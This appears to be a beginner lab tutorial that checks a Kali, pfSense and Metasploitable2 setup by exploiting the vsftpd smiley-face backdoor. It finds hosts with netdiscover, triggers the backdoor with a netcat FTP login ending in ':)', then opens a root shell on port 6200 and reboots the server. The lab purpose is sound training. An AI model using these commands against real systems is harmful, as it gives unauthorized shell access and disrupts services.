# Connection Test
Now that everything is installed, we can test and make sure that everything works together, and the hacking can begin. We will do this by taking advantage of a back door on the metasploitable2 server.

Performing the following steps will exploit the backdoor vulnerability:
1. Start the following VMs
  - Kali
  - pfSense
  - Metasploitable2
2. Within the Kali VM, go into Firefox and pull up the Metasploitable2 server by typing:
https://<METASPLOITABLE2_VM_IP_ADDRESS>
3. Open a terminal and run the following command:
``` 
sudo netdiscover
```
A table like the following should appear within 2 interface results
```
 Currently scanning: Finished!   |   Screen View: Unique Hosts              
                                                                            
 255 Captured ARP Req/Rep packets, from 2 hosts.   Total size: 15300        
 _____________________________________________________________________________________
   IP                     At MAC Address           Count  Len   MAC Vendor / Hostname      
 -------------------------------------------------------------------------------------
 <PFSENSE_IP>              <PFSENSE_MAC>           254   15240  PCS Systemtechnik GmbH   
 <METASPLOITABLE2_IP>      <METASPLOITABLE2_MAC>   1       60   PCS Systemtechnik GmbH 
```

4. We will use netcat in order to exploit through Metasploitable2's back door. Do so through the following command:
```
nc <METASPLOITABLE2_VM_IP_ADDRESS> 21
user Hacker:)
pass invalid
```
This will activate access to the shell of Metasploitable2's server over port 21 for FTP. 

7. Connect to the server shell over port 6200 by opening another terminal window, and typing the following command:
```
nc -v <METASPLOITABLE2_VM_IP_ADDRESS> 6200
```
After you connect, it may seem that the interface isn't responsive. Type the **ls** command to view the current directory to verify connectivity. 
8. To see if you have true access, run basic linux commands like the following to view the user and restart the server: 
```
whoami
reboot
```
Once you've restarted it, Congratulations!!! You've just completed you're 1st hack. There's a lot more hacks to complete, so head on over to [Part 1](../Part-1/Arp-Spoof.md)
